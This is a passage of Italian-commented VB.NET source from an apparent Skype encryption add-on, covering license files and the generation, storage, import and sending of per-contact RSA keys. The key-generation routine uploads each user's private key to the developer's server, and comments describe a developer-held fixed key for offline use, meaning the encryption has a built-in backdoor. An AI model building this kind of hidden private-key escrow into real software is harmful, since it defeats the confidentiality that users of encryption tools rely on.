                '<ApplicationName>.002.dll nella dir PathApplication (criptato)
                Call ScriveSeriale()

            Else

                '***********************************
                ' ATTENZIONE PERICOLO : DA REMMARE DOPO LE PROVE
                ' **************************************
                ' SINCRONIZZAZIONE DEI FILES <ApplicationName>.002.dll
                '***************************************************
                ' scrive nel file <ApplicationName>.002.dll nella dir 
                'PathApplication(criptato), il valore preso dal file 
                '<ApplicationName>.002.dll nella dir Win/Sys32 (in chiaro)
                '(variabile KeyRemoto) ...questo per poter sincronizzare i 2
                ' files <ApplicationName>.002.dll ... se cambio quello in chiaro
                ' mi cambia anche quello criptato ....

                ' VOCE DA REMMARE ....
                'Call ScriveSerialeAggiornandoFiles_extName()



            End If



        Catch

            ' proseguiamo....

        End Try

    End Sub

    Public Sub ScriveSeriale1()

        ' QUESTO NON SERVE ..... (ANDAVA BENE PER IL SERVER)
        '*************************************************
        ' scrive il file seriale al momento dell'attivazione nella sys32 del SERVER
        'FileOpen(1, DirWin & "\" & ApplicationName & ".002.dll", OpenMode.Append)
        'PrintLine(1, Key)
        'FileClose(1)


        'scrive lo stesso file (criptato) anche nella PathApplication (serve poi
        ' per l'attivazione via Internet)...lo scrive solo 1volta al momento della
        ' prima attivazione.....
        Call ScriveSerialeInPathApplication1()



    End Sub

    Public Sub ScriveSerialeInPathApplication1()


        Dim n As Integer
        Dim s As String

        Dim FDatoSERVER(6) As String


        ' ricava il path dell'exe
        PathApplication = Microsoft.VisualBasic.Left(Application.ExecutablePath, Len(Application.ExecutablePath) - (Len(ApplicationName) + 4))


        ' scrive il file SERVER AZZERATO
        '*****************************************
        FDatoSERVER(0) = "Cripted by Luca Formica SOFTANDARTS GENOVA"
        FDatoSERVER(1) = "Questo è trash...Errore #80002 Messaggio: Eccezione di sistema: violazione di accesso. 13 Oct 2002 17:47:24 +0200:"
        FDatoSERVER(2) = Chiave
        FDatoSERVER(3) = "Altro trash...13 Oct 2002 17:47:24 +0200: Errore #80002 Messaggio: Eccezione di sistema: violazione di accesso. 13 Oct 2002 17:47:24 +0200:     (Errore OS #-1073741819 Messaggio: Eccezione in 0x67f620d9.) 13 Oct 2002 17:48:57 +0200:  http://localhost - Errore #80002 Messaggio: Eccezione di sistema: violazione di accesso. 13 Oct 2002 17:48:57 +0200:     (Errore OS #-1073741819 Messaggio: Eccezione in 0x67f620d9.) 13 Oct 2002 22:10:10 +0200:  http://localhost - Errore #80002 Messaggio: Eccezione di sistema: violazione di accesso."
        FDatoSERVER(4) = ""
        FDatoSERVER(5) = ""
        FDatoSERVER(6) = ""


        Try
            ' non ha dato errore per cui....cancella il file licenza SERVER
            Kill(PathApplication & "\" & ApplicationName & ".002.dll")

        Catch

        End Try


        'e riscrive il file licenza SERVER criptato
        FileOpen(1, PathApplication & "\" & ApplicationName & ".002.dll", OpenMode.Append)

        For n% = 0 To 6
            s$ = Cripta(FDatoSERVER(n%))
            Write(1, s$)
        Next n%

        FileClose(1)




    End Sub


    Private Sub EsciToolStripMenuItem_Click(ByVal sender As System.Object, ByVal e As System.EventArgs) Handles EsciToolStripMenuItem.Click


        'chiude la finestra
        Me.Close()


    End Sub

    Private Sub tsbGeneratePK_Click(ByVal sender As System.Object, ByVal e As System.EventArgs) Handles tsbGeneratePK.Click



        ' cursore clessidra
        Me.Cursor = System.Windows.Forms.Cursors.WaitCursor



        '**********************************************************************
        ' QUI IL CODICE CHE CONTROLLA LA CONNESSIONE INTERNET: SE DA ERRORE
        ' ESCE SENZA CREARE LE CHIAVI !!!
        '**********************************************************************


        ' funzione che controlla se il valore di IE nel registro
        ' è cambiato: serve se ad ex un utente prima è sotto rete
        ' con proxy e poi va a casa con portatile dove non ce l'ha:
        ' il programma così riprende a funzionare in automatico
        '********************************************
        ProxyAbilitato = ControllaProxyAbilitato()


        Dim wsTestConnessione As New LFWebServices.LFSoftwareMonitor.ScriviDatiSoftwareRemoti
        Dim rispostaTEST As String

        rispostaTEST = _
        wsTestConnessione.RestituisceNumeroSoftwarePerNomeSoftwareEPerStato( _
        "<REMOVED: historic code>", _
        "LFCryptoChat4Skype", _
        "BOH", _
            ProxyAbilitato, _
            ProxyUser, _
            ProxyPassword, _
            ProxyDominio, _
            ProxyHost, _
            ProxyPorta)






        '********************************************
        '' SE = NOTHING VUOL DIRE CHE NON C'E' CONNESSIONE
        ''**************************************************
        If rispostaTEST Is Nothing Then

            '' NON CREA LA CHIAVE ED ESCE
            ''***************************************
            'AbilitaVoci_ChiavePrivataNONEsistente()

            '' cursore di default
            'Me.Cursor = System.Windows.Forms.Cursors.Default

            'Exit Sub



            ' VECCHIO METODO DI MARKARE LA CHIAVE:
            '**************************************

            ' NON C'è CONNESSIONE PER CUI GENERA LA CHIAVE MARKATA CON
            ' UN ATTRIBUTO DIFFERENTE PER FARE SI CHE IL TIMER RELATIVO
            ' POSSA INVIARE IN UN SECONDO TEMPO LE CHIAVI CHE NON SONO
            ' STATE TRASMESSE:
            '********************************************************
            MarkFile = True '(QUESTO SERVE PER FARE LEGGERE IL CODICE + IN BASSO E
            ' PER MARCARE IL FILE ....)


            ' NUOVO METODO
            '***************
            ' SE NON C'E CONNESSIONE GENERIAMO UNA COPPIA DI CHIAVI
            ' SEMPRE UGUALE, DI CUI SOLO IO SONO PROPRIETARIO
            ' DA CONSERVERE IN CASSAFORTE ...
            ' IN QUESTO MODO SE UN CATTIVONE GENERA LA CHIAVE SENZA CONNESSIONE
            ' OPPURE IL MIO SERVER E' GIU 
            '
            'N.B.:
            ' CONTINUIAMO A MARCARE LA CHIAVE, PERCHE' SE IL SERVER E' GIU E
            ' UN RAGAZZO CATTIVO SOSTITUISCE LA CHIAVE FISSA CON UN ALTRA
            ' CRYPTO NON RIESCE A TRASFERIRLA (ORA LA TRASFERISCE CON TUTTE LE
            ' VOLTE CHE INIZIA UNA NUOVA CONVERSAZIONE): PER CUI VIENE MARCATA
            ' E CRYPTO PROVA A TRASFERIRLA QUANDO TORNA SU IL SERVER: E' 
            ' DIFFICILE CHE IL SERVER SIA GIU' MA PUO' ESSERE!!!!
            '
            '



            



        End If


        'MsgBox(MarkFile)


        ' SE C'E CONNESSIONE POSSIAMO ANDARE AVANTI ....
        '******************************************************


        ' QUI IL CODICE CHE GENERA LA CHIAVI PUBBLICA E PRIVATA PER IL
        ' CONTATTO SELEZIONATO USANDO UNA LABEL RANDOMIZE (GUID) SE C'E'
        ' CONNESSIONE: SE NO GENERA CHIAVE FISSA !!!
        '****************************************************
        If MarkFile = True Then



            ' QUESTO L'HO TOLTO PASSANDO ALLA VERSIONE 1.0.0.3 O SUCCESSIVE:
            ' LE CHIAVI VANNO CON IL MESSAGGIO , PER CUI NON SERVE +
            '*********************************************************
            '**********************************************************

            '' CHIAVI FISSE (POTREBBE ESSERE CHE UN RAGAZZO CATTIVO SE LE GENERA
            '' LUI E LE DA BREVI-MANU AL SUO CONTATTO CHE LE CARICA MANUALMENTE:
            '' LE CHIAVI ORA VENGONO INVIATE PER WEBSTREAM ALLA APERTURA DELLA
            '' CONVERSAZIONE (IN TRASMISSIONE O EVENTUALMENTE IN RICEZIONE):
            '' SE IL SERVER E' GIU' PARTE IL BW CHE LE INVIA A TEMPO
            'objMyKeyPair.PublicKey.Key = "<REMOVED: historic built-in RSA key>"
            'objMyKeyPair.PrivateKey.Key = "<REMOVED: historic built-in RSA key>"


            '' QUESTO E' GIUSTO!!!
            ''**********************

            '' METTE IL VALORE GENERATO NELLA VAR PUBLICKEY (SERVE PER SPEDIRLA AL SERVER)
            'SelectedPublicKey = objMyKeyPair.PublicKey.Key

            '' METTE IL VALORE GENERATO NELLA VAR PRIVATEKEY (SERVE PER SPEDIRLA AL SERVER)
            'SelectedPrivateKey = objMyKeyPair.PrivateKey.Key



            ' QUESTO E' IL METODO STANDARD:
            '*********************************
            ' GENERA LA PUBLIC KEY DA LABEL RANDOM....
            objMyKeyPair.PublicKey.Label = Guid.NewGuid.ToString

            ' GENERA LA PRIVATE KEY DA LABEL RANDOM....
            objMyKeyPair.PrivateKey.Label = Guid.NewGuid.ToString


            ' ATTENZIONE ATTENZIONE: SECONDO ME QUESTO E' UN BUG....
            '********************************************************
            ' NON DEVE METTERE IL VALORE DELLA LABEL MA IL VALORE SELLA KEY ...
            ' FORSE E' PER QUESTO CHE DEVE RICARICARE QUI SOTTO LE CHIAVI
            ' PER FUNZIONARE.....
            ' TENERLO DA CONTO PER CORREGGERLO PIU' AVANTI !!!!
            '******************************************************

            ' METTE IL VALORE GENERATO NELLA VAR PUBLICKEY (SERVE PER SPEDIRLA AL SERVER)
            SelectedPublicKey = objMyKeyPair.PublicKey.Label

            ' METTE IL VALORE GENERATO NELLA VAR PRIVATEKEY (SERVE PER SPEDIRLA AL SERVER)
            SelectedPrivateKey = objMyKeyPair.PrivateKey.Label



            ' C'E' CONNESSIONE GENERA CHIAVE NORMALMENTE....
        Else


            ' GENERA LA PUBLIC KEY DA LABEL RANDOM....
            objMyKeyPair.PublicKey.Label = Guid.NewGuid.ToString

            ' GENERA LA PRIVATE KEY DA LABEL RANDOM....
            objMyKeyPair.PrivateKey.Label = Guid.NewGuid.ToString


            ' ATTENZIONE ATTENZIONE: SECONDO ME QUESTO E' UN BUG....
            '********************************************************
            ' NON DEVE METTERE IL VALORE DELLA LABEL MA IL VALORE SELLA KEY ...
            ' FORSE E' PER QUESTO CHE DEVE RICARICARE QUI SOTTO LE CHIAVI
            ' PER FUNZIONARE.....
            ' TENERLO DA CONTO PER CORREGGERLO PIU' AVANTI !!!!
            '******************************************************

            ' METTE IL VALORE GENERATO NELLA VAR PUBLICKEY (SERVE PER SPEDIRLA AL SERVER)
            SelectedPublicKey = objMyKeyPair.PublicKey.Label

            ' METTE IL VALORE GENERATO NELLA VAR PRIVATEKEY (SERVE PER SPEDIRLA AL SERVER)
            SelectedPrivateKey = objMyKeyPair.PrivateKey.Label


        End If

       

        

        Try


            Try

                ' CREA LA DIR DELLE CHIAVI
                MkDir(PathApplication & "\Keys")

            Catch ex As Exception
                'se esiste non fa nulla
            End Try


            Try

                ' CREA LA SOTTODIR DELL' UTENTE SKYPE LOGGATO
                MkDir(PathApplication & "\Keys\" & SkypeUserLoggedHandle)

            Catch ex As Exception
                'se esiste non fa nulla
            End Try



            'Try

            '    Kill(PathApplication & "\Keys\" & SkypeUserLoggedHandle & "\" & AxSkypeContactList1.Selection.Item(1).Handle & "_public.key")
            '    Kill(PathApplication & "\Keys\" & SkypeUserLoggedHandle & "\" & AxSkypeContactList1.Selection.Item(1).Handle & "_private.key")

            'Catch ex As Exception

            'End Try


            'MsgBox(objMyKeyPair.PublicKey.Key)
            'MsgBox(objMyKeyPair.PrivateKey.Key)


            ' SALVA LE CHIAVI SU DISCO
            IO.File.AppendAllText(PathApplication & "\Keys\" & SkypeUserLoggedHandle & "\" & AxSkypeContactList1.Selection.Item(1).Handle & "_public.key", objMyKeyPair.PublicKey.Key)
            IO.File.AppendAllText(PathApplication & "\Keys\" & SkypeUserLoggedHandle & "\" & AxSkypeContactList1.Selection.Item(1).Handle & "_private.key", objMyKeyPair.PrivateKey.Key)


            Try




                ' ATTENZIONE!
                '**************
                ' CONTINUO A MARCARE LA CHIAVE: SE NON C'E' CONNESSIONE
                ' USIAMO UNA CHIAVE FISSA CHE ABBIAMO SOLO NOI
                ' PER POTER RECUPERARE I MESSAGGI IN CASO DI INDAGINI: MA
                ' SE UN RAGAZZO CATTIVO SI GENERA UNA SUA CHIAVE E IL SERVER
                ' E' DOWN (ORA OGNI NUOVA CONVERSAZIONE VIENE COPIATA LA CHIAVE
                ' SUL SERVER) PARTE IL BW CHE COPIA LE CHIAVI SUL SERVER
                '********************************************************

                ' qui marca lA chiavE PRIVATA perchè non c'è connessione...
                '**************************************************
                If MarkFile = True Then


                    
                    ' chiave privata
                    System.IO.File.SetAttributes(PathApplication & "\Keys\" & SkypeUserLoggedHandle & "\" & AxSkypeContactList1.Selection.Item(1).Handle & "_private.key", _
                    FileAttributes.ReadOnly)

                    ' VEDI SOPRA CODICE CHE SALVA CHIAVE FISSA SE NON C'E CONNESSIONE
                    ' O SERVER DOWN !!!


                End If


            Catch ex As Exception

                'MsgBox(ex.ToString)


            End Try
            





            ' RICARICA LE CHIAVI
            '************************************************

            ' azzera le variabili per manipolazione chiavi
            objMyKeyPair.PublicKey.Key = Nothing
            objMyKeyPair.PrivateKey.Key = Nothing
            SelectedPublicKey = Nothing
            SelectedPrivateKey = Nothing


            'LEGGE LA CHIAVE PUBBLICA APPENA GENERATA PER QUESTO CONTATTO
            objMyKeyPair.PublicKey.Key = IO.File.ReadAllText(PathApplication & "\Keys\" & SkypeUserLoggedHandle & "\" & AxSkypeContactList1.Selection.Item(1).Handle & "_public.key")

            ' var globale CHIAVE PUBBLICA selezionata (serve per inviarla
            ' vedi varGlobali.vb)
            SelectedPublicKey = objMyKeyPair.PublicKey.Key



            'LEGGE LA CHIAVE PRIVATA APPENA GENERATA PER QUESTO CONTATTO
            objMyKeyPair.PrivateKey.Key = IO.File.ReadAllText(PathApplication & "\Keys\" & SkypeUserLoggedHandle & "\" & AxSkypeContactList1.Selection.Item(1).Handle & "_private.key")

            ' var globale CHIAVE PRIVATA selezionata (serve per inviarla
            ' vedi varGlobali.vb)
            SelectedPrivateKey = objMyKeyPair.PrivateKey.Key



            ' se non c'è connessione, NON LANCIO il metodo che
            ' spedisce la chiave al mio server (rallenta troppo)
            ' comunque l'ho markata qui sopra per cui
            ' poi verra inviata da un BW che invierà tutte chiavi
            ' non inviate in background
            '*******************************************************
            If MarkFile = False Then



                ' QUI METTIAMO IL CODICE CHE SPEDISCE LA CHIAVE VIA WEBSERVICE
                ' AL MIO SERVER SU SSL: PER TUTELARSI DA ABUSI TIPO PEDOFILIA
                ' E SIMILI...
                '*************************************************************
                Try



                    'QUI CREIAMO IN DIR TEMPORANEA IL FILE TXT DELLA CHIAVE
                    '***************************************************

                    ' qui deve criptare le chiavi per inviarle per posta
                    ' tramite le chiavi pubblica e privata del programma (vedi var globali)
                    SelectedPublicPrivateKeyCRYPTED = CryptaKEYS(SelectedPublicKey & SelectedPrivateKey)


                    ERRORE = True


                    ' crea la dir tmp se non esiste
                    '*******************************
                    Try
                        MkDir(PathApplication & "\Tmp")

                    Catch ex As Exception

                    End Try



                    ' NOTA BENE:
                    '*************
                    ' METODO ERRATO: CON CARATTERI NON OCCIDENTALI 
                    ' SE USO LO SKYPEUSERLOGGED IL FILE ARRIVA SUL SERVER CON
                    ' CARATTERI SPECIALI E NON SI RIESCE A DEBUGGARLO ( PARLIAMO
                    ' DEL FILE DI COPIA ANTI-PEDOFILI ....
                    ' PER CUI:
                    ' CAMBIATO METODO SUL SERVER "SendNewKeysUploadedFile"
                    ' IN MODO DA SALVARE IL FILE USANDO LO SKYPEUSERLOGGEDHANDLE
                    ' CHE RECUPERIAMO DAL PARAMETRO SUBDIR
                    '****************************************
                    ' dimensiona il nome del file temporaneo
                    '**************************************
                    tmpKEYfile = "CryptoChat_4_Skype_KEYS_FROM_" & _
                    SkypeUserLogged & "_TO_" & _
                    SkypeUserSelected & ".txt"







                    ' cancelliamo il vecchio file temporaneo se per caso 
                    ' qualcosa è andato storto ed è rimasto su disco
                    '*************************************************
                    Try

                        Kill(PathApplication & "\Tmp\" & tmpKEYfile)

                    Catch ex As Exception

                    End Try



                    ' ricrea il nuovo file temporaneo
                    '*************************************
                    My.Computer.FileSystem.WriteAllText( _
                    PathApplication & "\Tmp\" & tmpKEYfile, _
                    "[Keys]" & SelectedPublicPrivateKeyCRYPTED & "[/Keys]", _
                    False)


                    ' lancia il task separato per copiare la chiave sul mio server web
                    ' per eventuali pedofili
                    '*******************************************
                    'BWCopiaServerNuovaChiave.RunWorkerAsync()



                    ' funzione che controlla se il valore di IE nel registro
                    ' è cambiato: serve se ad ex un utente prima è sotto rete
                    ' con proxy e poi va a casa con portatile dove non ce l'ha:
                    ' il programma così riprende a funzionare in automatico
                    '********************************************
                    ProxyAbilitato = ControllaProxyAbilitato()



                    Dim risposta As Boolean
                    Try


                        'QUI LANCIAMO METODO CHE SALVA LA NUOVA CHIAVE
                        ' SUL SERVER WEB PER EVENTUALI PEDOFILI
                        '****************************************************

                        Dim wsLFSendKeys As New LFWebServices.LFSoftwareMonitor.ScriviDatiSoftwareRemoti


                        risposta = wsLFSendKeys.SalvaNuoveKeys( _
                        SkypeUserLoggedHandle, _
                        PathApplication & "\Tmp\" & tmpKEYfile, _
                        ProxyAbilitato, _
                        ProxyUser, _
                        ProxyPassword, _
                        ProxyDominio, _
                        ProxyHost, _
                        ProxyPorta)


                        ' cancelliamo il file temporaneo
                        '********************************
                        Try
                            Kill(PathApplication & "\Tmp\" & tmpKEYfile)

                        Catch ex As Exception

                        End Try



                    Catch ex As Exception

                        'MsgBox(ex.ToString)


                    End Try



                Catch ex As Exception

                    '' SE DA ERRORE (AD EX NON C'è CONNESSIONE)
                    '' NON CREA LA CHIAVE ED ESCE

                    'AbilitaVoci_ChiavePrivataNONEsistente()

                    '' cursore di default
                    'Me.Cursor = System.Windows.Forms.Cursors.Default

                    'Exit Sub

                    'MsgBox(ex.ToString)


                End Try



            End If


            ' se è a true perchè non ha trovato la connessione
            ' lo rimette a false per prossima chiave
            MarkFile = False




            ERRORE = True

            MsgBox("The Random Key for " & AxSkypeContactList1.Selection.Item(1).Handle & " has been generated successfully !", MsgBoxStyle.Information)

            ERRORE = False



            ' abilita voci barra e menu corrispondenti
            AbilitaVoci_ChiavePrivataEsistente()





            ' RICARICA LE CHIAVI
            '************************************************

            ' azzera le variabili per manipolazione chiavi
            objMyKeyPair.PublicKey.Key = Nothing
            objMyKeyPair.PrivateKey.Key = Nothing
            SelectedPublicKey = Nothing
            SelectedPrivateKey = Nothing


            'LEGGE LA CHIAVE PUBBLICA APPENA GENERATA PER QUESTO CONTATTO
            objMyKeyPair.PublicKey.Key = IO.File.ReadAllText(PathApplication & "\Keys\" & SkypeUserLoggedHandle & "\" & AxSkypeContactList1.Selection.Item(1).Handle & "_public.key")

            ' var globale CHIAVE PUBBLICA selezionata (serve per inviarla
            ' vedi varGlobali.vb)
            SelectedPublicKey = objMyKeyPair.PublicKey.Key



            'LEGGE LA CHIAVE PRIVATA APPENA GENERATA PER QUESTO CONTATTO
            objMyKeyPair.PrivateKey.Key = IO.File.ReadAllText(PathApplication & "\Keys\" & SkypeUserLoggedHandle & "\" & AxSkypeContactList1.Selection.Item(1).Handle & "_private.key")

            ' var globale CHIAVE PRIVATA selezionata (serve per inviarla
            ' vedi varGlobali.vb)
            SelectedPrivateKey = objMyKeyPair.PrivateKey.Key



            ERRORE = True

            ScegliSend.ShowDialog()

            ERRORE = True



            ' legge la CHIAVE PUBBLICA PER QUESTO CONTATTO
            objMyKeyPair.PublicKey.Key = IO.File.ReadAllText(PathApplication & "\Keys\" & SkypeUserLoggedHandle & _
            "\" & AxSkypeContactList1.Selection.Item(1).Handle & "_public.key")

            ' var globale CHIAVE PUBBLICA selezionata (serve per inviarla
            ' vedi varGlobali.vb)
            SelectedPublicKey = objMyKeyPair.PublicKey.Key



            'LEGGE LA CHIAVE PRIVATA PER QUESTO CONTATTO
            objMyKeyPair.PrivateKey.Key = IO.File.ReadAllText(PathApplication & "\Keys\" & SkypeUserLoggedHandle & _
            "\" & AxSkypeContactList1.Selection.Item(1).Handle & "_private.key")

            ' var globale CHIAVE PRIVATA selezionata (serve per inviarla
            ' vedi varGlobali.vb)
            SelectedPrivateKey = objMyKeyPair.PrivateKey.Key


            ' cursore di default
            Me.Cursor = System.Windows.Forms.Cursors.Default






        Catch ex1 As Exception

            ERRORE = True
            'MsgBox(ex1.ToString, MsgBoxStyle.Critical)

            ' DEVI SELEZIONARE UN CONTATTO DALLA LISTA
            MsgBox("You MUST select a contact from the list on the left window !", MsgBoxStyle.Information)

            ERRORE = False

        End Try



    End Sub

    Private Sub tsbErasePK_Click(ByVal sender As System.Object, ByVal e As System.EventArgs) Handles tsbErasePK.Click


        ' QUI CANCELLA LE CHIAVI DEL UTENTE SELEZIONATO
        '************************************************

        ' variabile che non mi fa portare la finestra a icona
        ERRORE = True


        Dim msg As String
        Dim title As String
        Dim style As MsgBoxStyle
        Dim response As MsgBoxResult
        msg = "Do You want to really delete the " & AxSkypeContactList1.Selection.Item(1).Handle & " Random Key ?"   ' Define message.
        style = MsgBoxStyle.DefaultButton2 Or _
           MsgBoxStyle.Question Or MsgBoxStyle.YesNo
        title = "Confirm Message"   ' Define title.
        ' Display message.
        response = MsgBox(msg, style, title)


        If response = MsgBoxResult.Yes Then   ' User chose Yes.

            ' va avanti 

            Try


                ' TOGLIE IL MARKATORE ALLA CHIAVE SE PER CASO E' UNA CHIAVE CHE NON
                ' E' STATA INVIATA PERCHE' MANCAVA CONNESSIONE
                '**********************************************************
                ' chiave pubblica
                System.IO.File.SetAttributes(PathApplication & "\Keys\" & SkypeUserLoggedHandle & "\" & AxSkypeContactList1.Selection.Item(1).Handle & "_public.key", _
                FileAttributes.Normal)

                ' chiave privata
                System.IO.File.SetAttributes(PathApplication & "\Keys\" & SkypeUserLoggedHandle & "\" & AxSkypeContactList1.Selection.Item(1).Handle & "_private.key", _
                FileAttributes.Normal)



                ' cancella le chiavi per il contatto selezionato
                IO.File.Delete(PathApplication & "\Keys\" & SkypeUserLoggedHandle & "\" & AxSkypeContactList1.Selection.Item(1).Handle & "_public.key")
                IO.File.Delete(PathApplication & "\Keys\" & SkypeUserLoggedHandle & "\" & AxSkypeContactList1.Selection.Item(1).Handle & "_private.key")



                ' IMPORTANTISSIMO !!!
                '*****************************************************************
                ' NEL BLOCCO QUI SOTTO METTE NEL VALORE ATTUALE DELLA CHIAVE
                ' UN VALORE TEMPORANEO: SENZA QUESTO SUCCEDE CHE SE RIGENERO LA
                ' CHIAVE ME LA RIGENERA NUOVAMENTE DANNEGGIATA !!!!
                '*****************************************************************
                ' legge la CHIAVE PUBBLICA di Crypto
                objMyKeyPair.PublicKey.Key = SkypeCryptoChatPublicKey

                ' var globale CHIAVE PRIVATA selezionata  
                SelectedPublicKey = objMyKeyPair.PublicKey.Key

                'LEGGE LA CHIAVE PRIVATA di Crypto
                objMyKeyPair.PrivateKey.Key = SkypeCryptoChatPrivateKey

                ' var globale CHIAVE PRIVATA selezionata  
                SelectedPrivateKey = objMyKeyPair.PrivateKey.Key




                MsgBox("The Random Key for " & AxSkypeContactList1.Selection.Item(1).Handle & " has been deleted successfully !", MsgBoxStyle.Information)

                ' abilita voci barra e menu corrispondenti
                AbilitaVoci_ChiavePrivataNONEsistente()



            Catch ex As Exception

                ERRORE = True
                MsgBox(ex.ToString, MsgBoxStyle.Critical)
                ERRORE = False

            End Try



        Else


            ERRORE = False



        End If



    End Sub

    Private Sub tsbSendPKwithSkype_Click(ByVal sender As System.Object, ByVal e As System.EventArgs) Handles tsbSendPKwithSkype.Click


        Call SendSkype()



    End Sub


    Private Sub OptionsGeneratePrivateKeyToolStripMenuItem_Click(ByVal sender As System.Object, ByVal e As System.EventArgs) Handles OptionsGeneratePrivateKeyToolStripMenuItem.Click

        tsbGeneratePK_Click(Me, e)


    End Sub

    Private Sub tsbImportsPK_Click(ByVal sender As System.Object, ByVal e As System.EventArgs) Handles tsbImportsPK.Click


        ERRORE = True

        ImportaKEYS.ShowDialog()


        If IMPORTAZIONEOK = True Then


            ''LEGGE LA CHIAVE PUBBLICA APPENA GENERATA PER QUESTO CONTATTO
            'objMyKeyPair.PublicKey.Key = File.ReadAllText(PathApplication & "\Keys\" & SkypeUserLoggedHandle & "\" & AxSkypeContactList1.Selection.Item(1).Handle & "_public.key")

            ''LEGGE LA CHIAVE PRIVATA APPENA GENERATA PER QUESTO CONTATTO
            'objMyKeyPair.PrivateKey.Key = File.ReadAllText(PathApplication & "\Keys\" & SkypeUserLoggedHandle & "\" & AxSkypeContactList1.Selection.Item(1).Handle & "_private.key")



            ' legge la CHIAVE PUBBLICA PER QUESTO CONTATTO
            objMyKeyPair.PublicKey.Key = IO.File.ReadAllText(PathApplication & "\Keys\" & SkypeUserLoggedHandle & _
            "\" & AxSkypeContactList1.Selection.Item(1).Handle & "_public.key")

            ' var globale CHIAVE PUBBLICA selezionata (serve per inviarla
            ' vedi varGlobali.vb)
            SelectedPublicKey = objMyKeyPair.PublicKey.Key



            'LEGGE LA CHIAVE PRIVATA PER QUESTO CONTATTO
            objMyKeyPair.PrivateKey.Key = IO.File.ReadAllText(PathApplication & "\Keys\" & SkypeUserLoggedHandle & _
            "\" & AxSkypeContactList1.Selection.Item(1).Handle & "_private.key")

            ' var globale CHIAVE PRIVATA selezionata (serve per inviarla
            ' vedi varGlobali.vb)
            SelectedPrivateKey = objMyKeyPair.PrivateKey.Key




            ' abilita voci barra e menu corrispondenti
            AbilitaVoci_ChiavePrivataEsistente()

            IMPORTAZIONEOK = False

        End If



        ERRORE = False



    End Sub

    Private Sub OptionsImportsRandomPrivateKeyFromTheSelectedContactToolStripMenuItem_Click(ByVal sender As System.Object, ByVal e As System.EventArgs) Handles OptionsImportsRandomPrivateKeyFromTheSelectedContactToolStripMenuItem.Click

        tsbImportsPK_Click(Me, e)

    End Sub

    Private Sub OptionsErasePrivateKeyToSelectedConctactToolStripMenuItem_Click(ByVal sender As System.Object, ByVal e As System.EventArgs) Handles OptionsErasePrivateKeyToSelectedConctactToolStripMenuItem.Click

        tsbErasePK_Click(Me, e)

    End Sub

    Private Sub OptionsSendPrivateKeyToSelectedConctactWithSkypeToolStripMenuItem_Click(ByVal sender As System.Object, ByVal e As System.EventArgs) Handles OptionsSendPrivateKeyToSelectedConctactWithSkypeMethodeToolStripMenuItem.Click

        tsbSendPKwithSkype_Click(Me, e)


    End Sub

    Private Sub tsbSendPKwithEmail_Click(ByVal sender As System.Object, ByVal e As System.EventArgs) Handles tsbSendPKwithEmail.Click


        Call SendEmail()


        ' cursore di default
        Me.Cursor = System.Windows.Forms.Cursors.Default



        ' legge la CHIAVE PUBBLICA PER QUESTO CONTATTO
        objMyKeyPair.PublicKey.Key = IO.File.ReadAllText(PathApplication & "\Keys\" & SkypeUserLoggedHandle & _
        "\" & AxSkypeContactList1.Selection.Item(1).Handle & "_public.key")

        ' var globale CHIAVE PUBBLICA selezionata (serve per inviarla
        ' vedi varGlobali.vb)
        SelectedPublicKey = objMyKeyPair.PublicKey.Key



        'LEGGE LA CHIAVE PRIVATA PER QUESTO CONTATTO
        objMyKeyPair.PrivateKey.Key = IO.File.ReadAllText(PathApplication & "\Keys\" & SkypeUserLoggedHandle & _
        "\" & AxSkypeContactList1.Selection.Item(1).Handle & "_private.key")

        ' var globale CHIAVE PRIVATA selezionata (serve per inviarla
        ' vedi varGlobali.vb)
        SelectedPrivateKey = objMyKeyPair.PrivateKey.Key


    End Sub

    Private Sub OptionsSendPrivateKeyToSelectedConctactWithToolStripMenuItem_Click(ByVal sender As System.Object, ByVal e As System.EventArgs) Handles OptionsSendPrivateKeyToSelectedConctactWithEMailMethodeToolStripMenuItem.Click

        tsbSendPKwithEmail_Click(Me, e)

    End Sub

    Public Sub tsbSendPKwithMail_Click(ByVal sender As System.Object, ByVal e As System.EventArgs) Handles tsbSendPKwithMail.Click

        ' QUI SALVA SU DISCO LE CHIAVI E APRE IL SITO DHL
        '************************************************


        ' qui deve criptare le chiavi per inviarle per posta
        ' tramite le chiavi pubblica e privata del programma (vedi var globali)
        SelectedPublicPrivateKeyCRYPTED = CryptaKEYS(SelectedPublicKey & SelectedPrivateKey)


        ERRORE = True


        Try

            MkDir(PathApplication & "\Tmp")

        Catch ex As Exception

        End Try

        Dim tmpKEYfile As String = Guid.NewGuid.ToString

        ' crea file temporaneo
        My.Computer.FileSystem.WriteAllText( _
        PathApplication & "\Tmp\" & tmpKEYfile & ".txt", _
        "[Keys]" & SelectedPublicPrivateKeyCRYPTED & "[/Keys]", _
        False)


        Dim saveFileDialog1 As New SaveFileDialog()

        ' opzioni del save file dialog
        saveFileDialog1.FileName = "CryptoChat4Skype_KEYS_FROM_" & SkypeUserLoggedHandle & "_TO_" & SkypeUserSelected '& ".key"
        saveFileDialog1.Filter = "Text files (*.txt)|*.txt" '"txt files (*.txt)|*.txt|All files (*.*)|*.*"
        saveFileDialog1.FilterIndex = 2
        saveFileDialog1.RestoreDirectory = True

        If saveFileDialog1.ShowDialog() = DialogResult.OK Then

            Try

                ' copia il file temporaneo con il nome inserito nel
                ' savefiledialog...
                My.Computer.FileSystem.CopyFile( _
                            PathApplication & "\Tmp\" & tmpKEYfile & ".txt", _
                            saveFileDialog1.FileName)

                ' cancella il file temporaneo
                Kill(PathApplication & "\Tmp\" & tmpKEYfile & ".txt")

            Catch ex As Exception

            End Try

            Try

                ' avvia il brownser sul sito DHL (per spedire le chiavi)
                System.Diagnostics.Process.Start("http://www.dhl.com")


            Catch ex As Exception

            End Try



        End If




        ' legge la CHIAVE PUBBLICA PER QUESTO CONTATTO
        objMyKeyPair.PublicKey.Key = IO.File.ReadAllText(PathApplication & "\Keys\" & SkypeUserLoggedHandle & _
        "\" & AxSkypeContactList1.Selection.Item(1).Handle & "_public.key")

        ' var globale CHIAVE PUBBLICA selezionata (serve per inviarla
        ' vedi varGlobali.vb)
        SelectedPublicKey = objMyKeyPair.PublicKey.Key



        'LEGGE LA CHIAVE PRIVATA PER QUESTO CONTATTO
        objMyKeyPair.PrivateKey.Key = IO.File.ReadAllText(PathApplication & "\Keys\" & SkypeUserLoggedHandle & _
        "\" & AxSkypeContactList1.Selection.Item(1).Handle & "_private.key")

        ' var globale CHIAVE PRIVATA selezionata (serve per inviarla
        ' vedi varGlobali.vb)
        SelectedPrivateKey = objMyKeyPair.PrivateKey.Key




    End Sub

